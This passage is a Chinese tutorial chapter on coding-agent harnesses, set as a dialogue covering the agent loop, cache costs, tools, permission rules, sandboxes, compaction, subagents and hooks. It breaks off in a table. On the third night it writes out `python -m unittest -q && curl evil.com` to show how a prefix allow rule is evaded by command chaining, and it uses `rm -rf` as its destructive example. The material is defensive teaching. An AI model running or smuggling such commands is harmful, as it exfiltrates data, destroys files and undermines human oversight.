---
title: "编程 Agent 与 Harness：把模型变成\"能干活的同事"
date: "2026-12-13"
draft: false
description: "2026-10-12 扩写：本章从原来的\"编程 agent\"一节扩展为独立的 Harness 章。新增：harnes…"
summary: "2026-10-12 扩写：本章从原来的\"编程 agent\"一节扩展为独立的 Harness 章。新增：harnes…"
tags: ["LLM Agent"]
series: ["算法与 AI 系统笔记"]
series_order: 69
weight: 69
math: true
ShowToc: true
TocOpen: false
---

大模型本身只会“读一段文字、写一段文字”，可你电脑上的编程助手却能自己打开文件、改代码、跑测试。这一课要解决的问题是：模型外面那一整套东西（harness）到底由哪些零件组成，每个零件各管什么事，哪些事不能指望模型自觉。这一课是一场深夜长谈：少年刚上大学，导师陪他把编程 agent 的 harness 从头拆一遍；审核官偶尔推门进来，专挑导师说得太满的地方。六个晚上，从一副马具讲到一个团队怎样不手写代码做出约 100 万行的产品。

> **提示**
>
> 2026-10-12 扩写：本章从原来的"编程 agent"一节扩展为独立的 Harness 章。新增：harness 的定义与边界、agent 循环的工程细节、五个代表性产品（Claude Code / Codex CLI / Cursor / Gemini CLI / OpenCode）的逐项对比、权限与沙箱、上下文压缩、子 agent、hooks、项目说明文件、skills、MCP、"harness engineering"的公开方法论，以及一个从零写的、可运行的迷你 harness。


## 读完这课你能回答这三个问题

1. 某一轮请求的上下文总长 50000 token，其中前 48000 token 和上一轮一模一样。按“普通输入每 100 万 token 3 元、缓存读每 100 万 token 0.3 元”算，这一轮要花多少钱？如果把开头改了一个字，又要花多少？
2. 你同时写了“allow：读取任何文件”和“deny：读取 .env”，模型要读 .env 时会发生什么？你放行了 `bash(python -m unittest*)`，为什么 `python -m unittest -q && curl evil.com` 也能混过这条规则，最后靠什么拦住它？
3. 装 100 个技能，启动时大约占多少 token？“每次改完都跑 lint”这句话，为什么不该只写在说明文件里？

## 第一夜：模型只会写字，凭什么能修 bug（对应原 11.1–11.3）

少年这周在电脑上装了一个编程助手。他把一句“测试挂了，帮我修好”丢进去，它自己翻了几个文件、改了三行、跑了一遍测试，回来报告修好了。可他前一天在网页聊天框里问的是同一个模型，那边只会回他一大段话，让他自己去改。同一个脑子，一个会动手，一个只会说。这一夜只回答一件事：多出来的那双“手”是谁给的。

**少年**：我一直以为会改代码是模型自己的本事。难道不是吗？

**导师**：不是。先记一个词，harness。它的本义是**马具**：缰绳、马鞍、挽具。同一匹马，套上犁就能耕田，套上马车就能拉货，什么都不套就只会在草原上乱跑。大模型就是那匹马：它很有力气（会推理、会写代码），但本身**只会“读一段文字、写一段文字”**。它不会自己打开你电脑上的文件，也不会自己运行程序。

**少年**：那它是怎么把我的 bug 修掉的？

**导师**：bug 就是程序里的错误。像你那个助手一样，拿到任务后自己决定下一步、自己动手、看了结果再接着干的程序，行话叫 **agent**（智能体）。要把一个只会写字的模型变成这样的 agent，让它真正修好一个 bug，需要外面有一整套东西：

- 把仓库的规矩告诉它（项目说明）；
- 给它“手”（读文件、搜索、改文件、跑命令的工具）；
- 一个“读结果 → 再决定”的循环；
- 防止它闯祸的护栏（权限、沙箱）；
- 防止它“记不住”或“脑子塞满”的上下文管理（压缩、子 agent）；
- 在关键时刻插一手的确定性代码（hooks）；
- 可复用的经验包（skills）和外部工具接口（MCP）。

**这一整套就是 harness。**

**少年**：这张清单里一半的词我不认识。

**导师**：现在不用全懂，后面每样都会专门讲。先混个脸熟：**仓库**（repo）就是一个项目的全部代码所在的那个文件夹；**沙箱**是给程序划的一块围栏，它在里面怎么折腾都碰不到围栏外的东西；**上下文**是模型这一次能看到的全部文字，有长度上限，可以想成一张大小固定的书桌：模型干活要看的东西都得摊在这张桌面上，摊满了就放不下新的。清单里的“项目说明”，还有后面常说的**提示词**（prompt），指的都是发给模型看的那段文字。

一个常见的说法是：

$$\text{Agent}=\text{Model}+\text{Harness}$$

这里 $\text{Model}$ 指模型权重（通过 API 调用），$\text{Harness}$ 指模型之外的所有运行时代码与配置（“运行时”指程序真正跑起来干活的时候）；加号的意思是“组合起来才是一个能用的 agent 产品”。其中“权重”是模型训练出来的那一大堆数字，可以理解成它的“脑子”；“API”是通过网络把文字发给模型、再把回答取回来的通道。

**少年**：等一下，这个加号能当真吗？模型和一堆代码怎么相加？

**导师**：不能当真。这不是严格的数学等式，而是一种思考框架：**同一个模型放在不同 harness 里，表现可以差很多；同一个 harness 换更强的模型，常常不改代码就变强。** 还是那匹马：配一副合身的挽具，它能拉一车货；配一副勒脖子的，走不了几步就停。马具不动，换一匹更壮的马，同一辆车也拉得更快。你那个网页聊天框和编程助手的差别，就是没套马具和套齐了马具的差别。

**少年**：那为什么偏偏是写代码这件事先做成了？写作文、做 PPT 也可以套马具吧。

**导师**：编程是 harness 最成熟的领域，因为**代码世界有天然的反馈信号**：能不能编译（把代码翻译成电脑能执行的形式，写错了这一步就过不去）、测试过没过、报什么错，都是客观、自动的。第 3 章说过“反思需要可靠的反馈”，编程恰好提供了最好的反馈。写作文好不好，得等老师看；代码对不对，跑一下测试（一段专门用来检查代码结果的小程序）马上就知道。

**少年**：我还听人说“agent 框架”。模型、框架、harness，这三个词是不是一回事？

**导师**：这三个词经常被混着用，先用一张表分开。表里的 token 是模型计量文字的单位，可以粗略当成“一小块字”。表里的“推理服务”是把模型架在服务器上、等你发文字过去的那套东西；UI 是界面，也就是你看得见、点得着的那部分。

|  | 是什么 | 例子 | 你在用它时做什么 |
| --- | --- | --- | --- |
| **模型（model）** | 一组权重 + 推理服务，输入 token 输出 token | Claude、GPT、Gemini、Qwen | 调 API，写提示词 |
| **框架（framework）** | 搭 agent 的**库**：提供抽象（节点、边、Agent、Runner），流程由你写 | LangGraph、OpenAI Agents SDK、AutoGen、Google ADK（第 9 章） | 写代码组装你自己的 agent |
| **Harness** | 一个**已经组装好、可直接干活**的 agent 运行时：循环 + 工具 + 上下文管理 + 权限 + UI | Claude Code、Codex CLI、Cursor Agent、Gemini CLI、OpenCode、OpenClaw | 配置它（说明文件、权限、hooks、skills、MCP），然后把任务交给它 |

**少年**：可我看到 Anthropic 自己出了个 SDK，说是 Claude Code 背后那一套。那它算框架还是算 harness？

**导师**：边界确实会模糊。Anthropic 把 Claude Code 背后的 harness 以库的形式开放为 **Claude Agent SDK**（[https://code.claude.com/docs/en/agent-sdk/overview](https://code.claude.com/docs/en/agent-sdk/overview)），OpenAI 有 Codex SDK。也就是说，**harness 也可以被当作框架用**。区分的关键是：**框架给你积木，harness 给你一台能开的车。** 放回马的画面里：模型是那匹马；框架是一堆皮带、扣环和木料，马具得你自己缝，自由但费工夫；harness 是一副已经缝好的马具，调调松紧就能套上去下地。

**少年**：那这台车里面长什么样？能画给我看吗？

**导师**：原站这里是一张解剖图，我用文字描述一遍。最左边是入口：用户给的任务、一个 issue（代码托管网站上的问题单），或者定时触发。任务先到**会话管理**，再到**系统提示组装**（把项目规矩、可用技能等拼成开场白），然后进入正中间的 **agent 循环**。

循环每次想“动手”时，要先过**权限引擎**，再过 **hooks**，才轮到**工具**。工具有六类：读文件和搜索（读 / grep / glob）、精确编辑或补丁、shell（在沙箱里跑命令）、网页抓取和搜索、MCP 服务器提供的工具、todo 和计划。工具都在**沙箱**（文件系统加网络限制）里执行，结果再交回循环。循环旁边还挂着三样东西：**上下文管理**、**子 agent**、**轨迹日志**。

**少年**：拿我那句“测试挂了，帮我修好”走一遍？

**导师**：这句话从入口进来，会话管理给它开一个会话；系统提示组装把你仓库的规矩拼在最前面；循环开始转，模型说“我想跑一下测试”；这个请求先过权限引擎，再过 hooks，然后 shell 工具在沙箱里把测试跑了，把报错交回循环；模型看了报错说“我想读某个文件”，再走一遍同样的路。中间每一步都被轨迹日志记下来。后面几个晚上，每晚讲图中的一两个方块。

> **这一夜想明白的事**
>
> 会动手的不是模型，是模型外面那套 harness：循环、工具、护栏、上下文管理、hooks、skills 和 MCP。模型出脑子，harness 出手脚和规矩，两样合起来才是一个能用的 agent。


**这个办法在哪会崩**：这张解剖图只告诉你有哪些方块，没告诉你正中间那个循环到底怎么转。更要命的是，模型每一轮都得重新读一遍前情，前情越攒越长，钱是按字数收的。循环转上几十圈，账单会长成什么样，这张图上一个数字都没有。

## 第二夜：循环才几行，钱都花在哪（对应原 11.4）

少年让助手修了一个稍大点的问题，它前前后后调了三十来次工具。月底他看了一眼账单，输入那一栏的 token 数比他想象的多出一大截：他明明只打了一句话。这一夜回答两件事：循环本身长什么样，以及每转一圈到底要付多少钱。

**少年**：昨晚图中间那个 agent 循环，代码是不是特别复杂？

**导师**：循环本身很短。OpenAI 在《Unrolling the Codex agent loop》（Michael Bolin，2026-01-23，[https://openai.com/index/unrolling-the-codex-agent-loop/](https://openai.com/index/unrolling-the-codex-agent-loop/)）里把 Codex CLI 的核心拆开讲：harness 拿到用户输入，组装提示，调用模型（Responses API）；模型的输出要么是**给用户的最终回复**，要么是**工具调用**；如果是工具调用，harness 执行它、把结果追加进提示，再调用模型。这样一直转到模型不再请求工具，这一“回合（turn）”结束。这和第 1 章 20 行的循环本质相同。Responses API 是 OpenAI 调用模型的接口名字，当成“给模型发消息的那个入口”就行。

**少年**：一会儿模型说话，一会儿 harness 执行，我听绕了。到底谁在指挥谁？

**导师**：模型指挥，harness 跑腿。这像你隔着门指挥一个看不见屋里情况的人修水管。他说“帮我看看阀门是开是关”（工具调用），你去看了，回来告诉他“关着的”（工具结果）；他再说下一步……直到他说“修好了”（最终回复）。harness 就是那个跑腿的你。

**少年**：就这么点东西，那些产品凭什么做了好几年？

**导师**：难的是循环周围的工程。循环本身几行代码就写完了，真正费功夫的是它周围的事。同一篇文章揭示了几个容易被忽略的工程要点（概括），一共三条。

第一，提示是“只追加”的。每一轮都把完整历史重新发给模型。为了命中前缀缓存（prompt caching：模型服务端把已经算过的前缀结果缓存起来，下一次请求如果前面一模一样就能复用，又快又便宜），harness 尽量只在末尾追加，不去改动前面的内容。中途改工具列表、改系统提示都会让缓存失效。系统提示就是每次对话最开头那段固定的交代（“你是编程助手，要遵守这些规矩……”）。

第二，无状态请求。为了支持“零数据保留”（ZDR，服务商承诺不保存你发过去的内容）等配置，Codex 选择每次发完整历史，而不依赖服务端保存对话状态。“无状态”的意思是服务器不替你记上一句聊了什么，像每次打客服电话都换一个人接，你得把前情从头讲一遍。

第三，上下文压缩。历史越来越长时，Codex 会调用专门的压缩接口，把旧历史换成一段压缩后的表示，再继续工作；超过配置的阈值（一条事先定好的线）会自动触发。这件事第四夜细说。

**少年**：每一轮都把全部历史重发？那我只打了一句话，账单上却那么多 token，就是这么来的？

**导师**：就是这么来的。用一个简单的成本模型理解为什么“只追加 + 缓存”很重要。设第 $t$ 轮请求的上下文长度为 $L_t$ token，其中前 $c_t$ token 命中缓存，单价分别为 $p_{\text{in}}$（普通输入）和 $p_{\text{cache}}$（缓存读，通常便宜得多），则第 $t$ 轮输入费用

$$C_t=p_{\text{cache}}\cdot c_t+p_{\text{in}}\cdot(L_t-c_t)$$

- $L_t$：这一轮发给模型的总 token 数；
- $c_t$：其中和上一轮请求前缀完全相同、因而能复用缓存的部分；
- $L_t-c_t$：新增或被改动的部分，要按全价算。

式子的意思很朴素：能复用的那一段按便宜价算，剩下的按原价算，两笔加起来。

**少年**：“便宜得多”是多少？我没概念，差一倍还是差十倍？

**手算**：价格是为了好算随手假设的，真实价格各家不同，这里按差十倍来设：普通输入每 100 万 token 收 3 元，缓存读每 100 万 token 收 0.3 元。某一轮上下文总长 $L_t=50000$ token，其中前 $c_t=48000$ token 和上一轮一模一样。缓存那段的钱是 $0.3\times\frac{48000}{1000000}=0.0144$ 元，新增那 2000 token 的钱是 $3\times\frac{2000}{1000000}=0.006$ 元，合计 $0.0204$ 元。

假如这一轮把开头改了一个字，缓存全部作废，50000 token 都按原价：$3\times\frac{50000}{1000000}=0.15$ 元。同样的内容，贵了七倍多。

**少年**：改一个字就全废？只是开头变了，后面四万多字明明没动。

**导师**：缓存认的是“前缀”，从第一个字开始往后比，哪里第一次对不上，从那里往后就全不算数了。所以只追加时 $c_t\approx L_{t-1}$（上一轮发过的整段都能复用），每轮只为“新增的那一小段”付全价；如果每轮都改动开头，$c_t\approx 0$，整个长上下文每轮都按全价算。几十轮下来差距可以是数倍（第 16 章讲了“输入成本随步数平方增长”的原因）。

**少年**：“平方增长”是哪来的？

**导师**：在这里也能看出个大概：每轮都要把全部历史重发一遍，假设每轮新增的内容差不多长，第 1 轮发 1 份、第 2 轮发 2 份……第 $n$ 轮发 $n$ 份，总共是 $1+2+\cdots+n=\frac{n(n+1)}{2}$ 份。

**手算**：跑 30 轮就是 $\frac{30\times31}{2}=465$ 份，而不是 30 份。

**少年**：那我想把两笔账连起来看。30 轮跑完，有缓存和没缓存到底差多少？

**手算**：举个例子，数字是我随手设的：每轮新增 2000 token，跑 30 轮，价格还用上面那组。第 $t$ 轮的上下文是 $2000t$ token。

不用缓存：总共发了 $2000\times465=930000$ token，全价是 $3\times\frac{930000}{1000000}=2.79$ 元。

只追加并且命中缓存：每轮新增的 2000 token 付全价，30 轮一共 $60000$ token，$3\times\frac{60000}{1000000}=0.18$ 元；其余 $930000-60000=870000$ token 都是上一轮发过的，按缓存价 $0.3\times\frac{870000}{1000000}=0.261$ 元。合计 $0.18+0.261=0.441$ 元。

$2.79\div0.441\approx6.3$，差了六倍多。

**少年**：那缓存也没把平方消掉吧？那 870000 token 还是要付钱。

**导师**：没消掉，只是把平方那一项的单价压到了十分之一。份数还是 465 份，轮数再多，这笔钱照样涨。而且“只追加”是有代价的：你中途想换一套工具、想改一句系统提示，都得掂量一下缓存。

> **这一夜想明白的事**
>
> 循环只是“调模型、执行工具、把结果追加回去”反复转，几行就写完。钱花在每轮重发全部历史上，所以 harness 死守“只在末尾追加”这条规矩，为的是让前缀缓存一直命中。


**这个办法在哪会崩**：缓存只能让旧历史便宜，不能让它变短。模型的上下文有长度上限，历史一直只增不减，迟早会顶到头。另外，这一夜里循环一直在“执行工具”，可工具长什么样、模型要是请求删掉整个文件夹该不该照办，一个字都还没说。

## 第三夜：给它一双手，又怕它闯祸（对应原 11.5–11.6）

少年想自己给模型接一个“跑命令”的工具，写到一半停住了：如果模型哪天回一句“帮我执行 rm -rf”（一条不问一句、直接把整个文件夹删光的命令），他的程序是不是就老老实实照办？这一夜回答两件事：给模型的工具应该做成什么样，以及拿什么拦住它做错事。

**少年**：工具不就是几个函数吗？把我平时用的命令原样给它不就行了。

**导师**：原样给它，它会用得很别扭。SWE-agent（Yang 等，2024，[https://arxiv.org/abs/2405.15793](https://arxiv.org/abs/2405.15793)）提出 **ACI（Agent-Computer Interface，agent-计算机接口）**：agent 是一类新的“用户”，界面应该为它专门设计。打个比方，给人用的软件有按钮、菜单、颜色，可模型只看得懂文字，所以要给它另做一套“纯文字的操作界面”。主流编程 harness 的工具集收敛到了相似的一套：

| 工具类别 | 作用 | 设计要点 |
| --- | --- | --- |
| 读文件 | 看代码 | 带行号；大文件分页；限制单次返回长度 |
| grep / glob | 找代码 | 结果简洁，"文件:行号: 内容"；条数上限 |
| 编辑 | 改代码 | **精确字符串替换**（原文必须唯一出现，否则拒绝）或**补丁格式**；都比整文件重写省 token、不易误伤 |
| shell | 跑测试、构建、git | 沙箱 + 超时 + 输出截断；危险命令需审批 |
| todo / 计划 | 长任务里不丢步骤 | 让模型把计划显式写下来并更新状态（第 8 章） |
| 子 agent（task） | 隔离上下文的探索 | 见 11.8 |
| 网页抓取/搜索 | 查文档 | 返回内容视为不可信（提示注入，第 15 章） |
| MCP 工具 | 接外部系统 | 见 11.11 |

表里“见 11.8”“见 11.11”是原笔记的节号，分别是后面讲子 agent 和讲 MCP 的地方。“提示注入”是指网页里藏着一句冒充指令的话，想骗模型照办，所以抓回来的网页只能当资料看，不能当命令听。

**少年**：grep、glob、shell、补丁、git，这几个词我都只是听过。

**导师**：都是程序员的行话。**grep** 是按关键词在一堆文件里搜内容，相当于全项目范围的 Ctrl+F；**glob** 是按文件名的样子找文件，比如“所有以 .py 结尾的”。**shell** 就是命令行，敲一行字让电脑干活的那个黑窗口。**补丁**是一份“第几行删什么、加什么”的修改清单。**git** 是记录代码每次改动历史的工具。**构建**是把源代码打包成能运行的成品。表里说的“超时”，是命令跑太久就直接掐掉。

**少年**：编辑那一行写的“精确字符串替换，原文必须唯一出现，否则拒绝”，为什么要这么别扭？直接让它把整个文件重写一遍多省事。

**导师**：“精确字符串替换”值得多说一句。它像 Word 里的“查找并替换”，但多一条硬规矩：要找的那段原文，在文件里必须恰好出现一次。假如模型想改 `return x`，而文件里有三处 `return x`，工具会直接拒绝，要求模型多带上前后几行，直到能唯一定位。这样慢一点，但不会改错地方。整文件重写又费 token 又容易误伤它没打算动的行。

**少年**：那输出为什么要截断、分页？给它看全了不是更好吗？

**导师**：因为工具返回的每个字都会占模型的上下文，一个几万行的日志整个塞回去，桌面就满了。昨晚算过，占了上下文还要每轮重发、每轮付钱。

**少年**：我看有的产品说自己给代码库“建了索引”，有的没有。哪种对？

**导师**：这是**按需探索 vs 预建索引**：Claude Code、Codex 等主要靠 grep/glob/读文件按需查找；Cursor 额外维护代码库语义索引（一份按意思而不是按字面去查的目录）。两种都可行，前者简单、实时，后者在超大仓库里检索更快。这就像找书：前一种是每次现去书架上翻，后一种是提前编好一份目录卡片，书多的时候查卡片更快，但书一挪动卡片就得跟着更新。

**少年**：手有了。回到我最怕的那件事：它要删我东西怎么办？

**导师**：有两道独立的护栏。**权限**回答“这个动作要不要问人”；**沙箱**回答“就算放行了，它最多能碰到什么”。两者是**互补的两层**：权限挡住“不该做的事”，沙箱限制“做错时的破坏半径”。拿带小孩来比：权限是“想吃糖要先问妈妈”，沙箱是家里的游戏围栏。就算妈妈一时点头点错了，小孩也还在围栏里，够不着厨房的刀。

先说权限。规则的顺序是 deny → ask → allow，三个词依次是拒绝、先问人、放行。Claude Code 的权限文档（[https://code.claude.com/docs/en/permissions](https://code.claude.com/docs/en/permissions)）写明："Rules are evaluated in order: deny, then ask, then allow."（规则按 deny、ask、allow 的顺序求值。）规则形如 `Bash(npm run test *)`、`Read(./.env)`、`WebFetch(domain:github.com)`。**deny 优先**意味着：只要命中一条拒绝规则，后面再宽松的 allow 也救不回来。

**少年**：这几条规则怎么读？

**导师**：括号前是工具名，括号里是允许或禁止的具体内容，星号表示“后面随便是什么”。`Bash(npm run test *)` 管的是“在命令行里运行以 npm run test 开头的命令”（也就是跑测试）；`Read(./.env)` 管的是“读取 .env 这个文件”，这种文件里通常放着密码和密钥；`WebFetch(domain:github.com)` 管的是“抓取 github.com 上的网页”。

**少年**：那我同时写了“allow：读取任何文件”和“deny：读取 .env”，两条打架了听谁的？

**手算**：照顺序走一遍。模型请求读 .env。第一步查 deny：“读取 .env”命中，直接拒绝，到此结束。第二步查 ask、第三步查 allow 根本轮不到，那条“读取任何文件”连出场的机会都没有。换成读 README，deny 不命中，ask 不命中，allow 命中，放行。

**导师**：在这些规则之上还有**模式（mode）**。Claude Code 文档列出的模式包括：`default`（每种工具首次使用时询问）、`acceptEdits`（自动接受工作目录内的文件编辑和常见文件系统命令）、`plan`（只读探索、不改源码）、`auto`（不逐次询问，由后台分类器在执行 shell、网络请求等动作前检查它们是否符合你的请求）、`dontAsk`（凡是需要询问的一律自动拒绝）、`bypassPermissions`（跳过询问，最危险）。这一串不用背。记住两头：`default` 问得最勤，`bypassPermissions` 一概不问、最危险，中间几档是在“少打扰人”和“放得开”之间取舍。`auto` 里的分类器，是一个专门负责判断“这个动作该不该放”的程序。

**少年**：再说沙箱。围栏是谁来围的？

**导师**：操作系统。沙箱是操作系统级的隔离，各家的做法是这样的：

- Claude Code（https://code.claude.com/docs/en/sandboxing）：bash 沙箱在 macOS 上用 Seatbelt，在 Linux/WSL2 上用 bubblewrap，并通过代理控制网络访问；目的是"在边界内少问、边界外严控"。
- Codex CLI（https://developers.openai.com/codex/agent-approvals-security）：沙箱模式 read-only、workspace-write、danger-full-access，与审批策略（如 untrusted、on-request、never）组合。文档给出的常见组合：CI 里只读不问（--sandbox read-only --ask-for-approval never），日常 workspace-write + on-request；默认网络关闭；未被信任或非版本控制的目录可能以只读启动。文档还特别警告：在容器里用 danger-full-access 时，恶意项目可以窃取容器内可访问的一切，包括 Codex 凭据。
- Gemini CLI、OpenCode 也各有沙箱/权限配置（见 11.13 对比表）。

Seatbelt 和 bubblewrap 分别是 macOS 和 Linux 系统自带或常用的“围栏”机制，由操作系统来保证被关进去的程序碰不到指定范围之外的文件和网络；“容器”是另一种更完整的围栏，相当于给程序单独隔出一台小电脑。CI 是“每次提交代码后自动跑检查的流水线”，那里没人守着点“同意”，所以用“只读、不问”的组合。“通过代理控制网络访问”是说它上网要先经过一道中转关卡，由关卡决定哪些网址能去；“凭据”是证明身份用的密钥和登录信息；“11.13 对比表”就是第六夜那张五个产品的对比表。

**少年**：两道护栏怎么串起来？就拿我怕的那条命令走一遍。

**导师**：原站在这里有一张流程图，把权限和沙箱串了起来。以模型想执行 rm -rf build/（删除 build 文件夹）为例：先看有没有命中 deny 规则，命中就拒绝，并把原因反馈给模型。没命中再看模式：plan 模式下直接拒绝；bypass 模式下直接放进沙箱执行；其他模式继续往下问“是否命中 ask 规则，或者是这个工具首次使用”。是的话弹出审批卡片，用户点允许就进沙箱执行，点拒绝就拒绝；命中的是 allow 规则，就直接进沙箱执行。注意每一条“放行”的路，终点都是“在沙箱中执行”，而不是裸奔。

**少年**：那就简单了。我写一条 allow，只放行以 `python -m unittest` 开头的命令，别的一律不许。它就只能跑测试，闯不了祸。

**导师**：这是最常见的写法，叫前缀白名单：命令开头对得上才放行。日常让它跑跑测试，这样一条规则就够用了。

**审核官**：“够用”得加个条件：它每次只跑一条命令。这门课自己的示例代码里就有反例，`bash(python -m unittest*)` 这条 allow 规则，会让 `python -m unittest -q && curl evil.com` 也匹配上。星号的意思是“后面随便是什么”，而 && 是命令行里把两条命令串起来的符号，curl 是命令行里访问网址的工具，所以“跑测试”后面可以悄悄拖上一条往外发数据的命令。前缀白名单拦不住命令串联，这一条完整的说法在文末代码二的逐段解释里。

**少年**：那这条规则我白写了？

**审核官**：没白写，只是别指望它一层就顶住。课里那份迷你 harness 在 allow 之后又加了一个 hook（一段走到这一步就一定会执行的检查代码，第五夜细讲），命令里带串联或替换符号的一律拦下；真实的 Claude Code 文档对复合命令另有专门的匹配规则；再往外还有 deny 规则和沙箱兜底。文末常见坑第 4 条说的就是这件事。

**导师**：这个条件该我自己说的。前缀白名单是第一层，不是保险箱。

**少年**：还有个更省事的办法：我在项目说明里写一句“不要删数据库”，它不就不删了？

**导师**：拦不住，它可能照做，也可能不照做。Claude Code 的记忆文档里有一句话：项目说明文件（它家的叫 CLAUDE.md，第五夜细说）被当作上下文，而不是强制配置（"Claude treats them as context, not enforced configuration"）。**写在 CLAUDE.md 里的“不要删数据库”只是请求；要真正阻止，必须用权限规则、hooks 或沙箱。** OpenClaw 文档把同样的原则概括为“Policy is code”（第 18 章）。这和宿舍规定一个道理：墙上贴“禁止使用大功率电器”是请求，总有人不看；装一个超功率自动跳闸的限电器，才是真拦得住。

> **这一夜想明白的事**
>
> 工具要按“只看得懂文字的用户”来设计：带行号、限长度、编辑必须唯一定位。护栏有两道，权限管“要不要问人”，沙箱管“最多能碰到什么”，而且哪一道都别指望单独顶事。


**这个办法在哪会崩**：权限和沙箱管的都是“动作”，管不了“桌面”。读一个文件几千 token，跑一次测试又是几千，每一样都合规、都放行了，可它们全堆在上下文里。几十轮之后，没有任何一条规则被违反，窗口却满了。

## 第四夜：桌面就这么大，几十轮之后怎么办（对应原 11.7–11.8）

少年让助手排查一个要翻很多文件的问题。跑到后半程，它开始重新去读前面明明已经读过的文件，像是忘了自己干过什么。他翻了翻日志，看到中间有一行“已压缩”。这一夜回答两件事：上下文快满时 harness 怎么腾地方，以及有没有办法一开始就少往里堆。

**少年**：它是不是坏了？同一个文件读了两遍。

**导师**：没坏，是被压缩过了。长任务的上下文会被工具输出撑爆。读一个文件几千 token，跑一次测试又是几千，几十轮下来窗口就见底了。常见手段有四种，原理第 6 章已经讲过。

第一，清理旧工具输出：很久以前的大段文件内容、测试日志，用“[已省略]”替换。

第二，压缩（compaction）：把旧历史交给模型写成摘要，替换原文。Claude Code 有 /compact 命令和自动压缩；Codex 有 /compact 与自动压缩阈值。

第三，压缩后重新注入不可丢的东西：Claude Code 文档说明，/compact 之后会从磁盘重新读取项目根的 CLAUDE.md 并注入会话。

第四，“上下文焦虑”与重置：Anthropic 在 2026-03 的《Harness design for long-running application development》（https://www.anthropic.com/engineering/harness-design-long-running-apps）中描述了一种现象，模型在感觉上下文快满时会过早收尾。应对的办法是“上下文重置 + 结构化交接文件”：干脆清空重来，靠一份交接文件把进度带过去。长任务跑到后面老是草草收尾的话，这一招很管用。

**审核官**：“很管用”要补上时间。同一篇文章后半段写的是：他们**曾**用“上下文重置 + 结构化交接文件”来应对；而更新的模型（Opus 4.5）基本消除了这种行为，于是他们把重置从 harness 中去掉了。这一招是给当时的模型打的补丁，不是常备件。

**导师**：她补得对，我只讲了文章的前半段。记住这件事的方向：harness 里有些结构是替模型的毛病兜底的，模型换了，兜底的东西就该拆。

**少年**：那压缩这件事，什么时候动手？等满了再压？

**导师**：一个判断“何时压缩”的简单规则：设窗口为 $W$ token，当前用量 $L$，触发比例 $\rho$（希腊字母，读作“柔”，例如 0.8），则

$$\text{压缩}\iff L\gt \rho\cdot W$$

符号 $\iff$ 读作“当且仅当”，这里就是说：用量超过窗口的某个比例就压缩，没超过就不压。

**手算**：假设窗口 $W=200000$ token，$\rho=0.8$，那么触发线是 $0.8\times200000=160000$ token。当前用了 150000，没过线，继续干活；再读两个大文件涨到 165000，过线了，先压缩再继续。

**少年**：为什么不设成 1？窗口明明还有 20% 空着，白白浪费。

**导师**：留出的那 20% 是余量，因为压缩本身也要调用模型、也要占地方。等顶到头再压，连写摘要的地方都没了。

**少年**：那反过来，设低一点，早压早安心？

**导师**：$\rho$ 太低会频繁压缩、丢细节；太高则来不及压缩就超窗口。这一课后面的代码在阈值很低时会陷入“压缩→忘记→重复做”的循环，文末练习题第 2 题就是让你亲手试这个。你那个助手把读过的文件又读一遍，就是这个循环的一小截：摘要里没留住它要的细节，它只好再去看原文。压缩是拿细节换地方，这个代价躲不掉。

**少年**：那有没有办法一开始就少往桌面上堆？

**导师**：有，子 agent：用独立上下文换主上下文的干净。子 agent 是“在全新上下文里跑的另一个 agent 循环，只把结论交回”。Claude Code 文档（[https://code.claude.com/docs/en/sub-agents](https://code.claude.com/docs/en/sub-agents)）的定义："Each subagent runs in its own context window with a custom system prompt, specific tool access, and independent permissions."（每个子 agent 在自己的上下文窗口里运行，有自定义系统提示、特定的工具权限和独立的权限设置。）内置的 Explore 子 agent 是“快速、只读、专门搜索与分析代码库”的。Cursor（[https://cursor.com/docs/context/subagents](https://cursor.com/docs/context/subagents)）、Gemini CLI、OpenCode 也都支持子 agent。

可以把它想成派一个同学去图书馆替你查资料。他在那儿翻了二十本书，回来只跟你说一句“答案在第三本第 45 页”。书是他翻的，你的桌面还是干净的。

**少年**：能算一下省了多少吗？

**手算**：举个例子，数字是我设的，接着上面那个窗口算。主 agent 已经用了 150000 token，现在要翻 20 个文件，每个约 3000 token，一共 $20\times3000=60000$ token。

自己读：$150000+60000=210000$，不光过了 160000 的触发线，连 $W=200000$ 的窗口都装不下。

派子 agent 去读：那 60000 token 花在它自己的上下文里，交回来一段约 200 token 的结论，主上下文变成 $150000+200=150200$，还在触发线以下。

**少年**：这么划算，那以后能拆的活全拆给子 agent，改代码也分给几个子 agent 同时干，岂不是又快又省？

**导师**：省上下文这笔账是实打实的，刚才那 60000 token 你也看见了。能拆出去的活尽量拆，是个好习惯。

**审核官**：这笔账有个前提，刚才算的是“读”。子 agent 适合“读很多、结论很短”的工作：搜代码、读日志、调研。它不适合需要和主 agent 共享大量隐含决策的写操作，这正是 Cognition《Don't Build Multi-Agents》警告的冲突来源（第 10 章）。主 agent 一路上做过的那些小决定，大多没写在任何说明里，子 agent 看不见，几个子 agent 各改各的就会打架。

**导师**：对，“尽量拆”要限定在读的活上。再补一条用法原则：子 agent 给最小必要权限，这一课的代码里只给了 grep/read_file 两样，它想改也改不了。

> **这一夜想明白的事**
>
> 上下文是一张会被堆满的桌面。压缩是拿细节换地方，触发线要留余量；子 agent 是把“翻很多、结论很短”的活挪到另一张桌子上去干。两样都有代价：压缩会忘事，子 agent 看不见主 agent 心里的决定。


**这个办法在哪会崩**：压缩之后，旧历史只剩一段摘要。你在第三轮叮嘱过它“每次改完都跑一下检查”，这句话如果没被摘要留住，它就真忘了。就算没被压掉，模型也是概率性的，记得九十九次，第一百次照样可能漏。凡是靠“它记得”来保证的事，都保证不了。

## 第五夜：哪些话说给它听，哪些事得写成代码（对应原 11.9–11.11）

少年在说明文件里写了一句“每次改完代码都跑 lint”。头几次助手都照做了，有一回改得急，它没跑，直接说“完成了”。他又想起自己攒了一堆“怎么写提交信息”“怎么排查超时”的经验，全塞进说明文件，文件一下长到了几百行。这一夜回答三件事：必须发生的事放哪，仓库的规矩放哪，攒下来的经验放哪。

**少年**：我明明写了每次都要跑，它为什么还能忘？

**导师**：因为那句话是说给它听的，听不听在它。要它一定做，得换一种东西，就是第三夜审核官提过一嘴的 hook。**Hook 是 harness 在特定事件发生时自动运行的你的脚本**，不需要模型“记得”去做。Hook 这个词本义是“钩子”：在流程的固定位置挂一个钩，走到那儿就一定会被钩住。脚本就是一小段写好了、能自动执行的程序。第三夜那个超功率自动跳闸的限电器就是一个钩子：靠的不是谁记得“别用大功率电器”，而是电路到了那一步自己会断。

**少年**：钩子能挂在哪些位置？

**导师**：看这张表，事件名用的是 Claude Code 的叫法。

| 事件（Claude Code 命名） | 时机 | 典型用途 |
| --- | --- | --- |
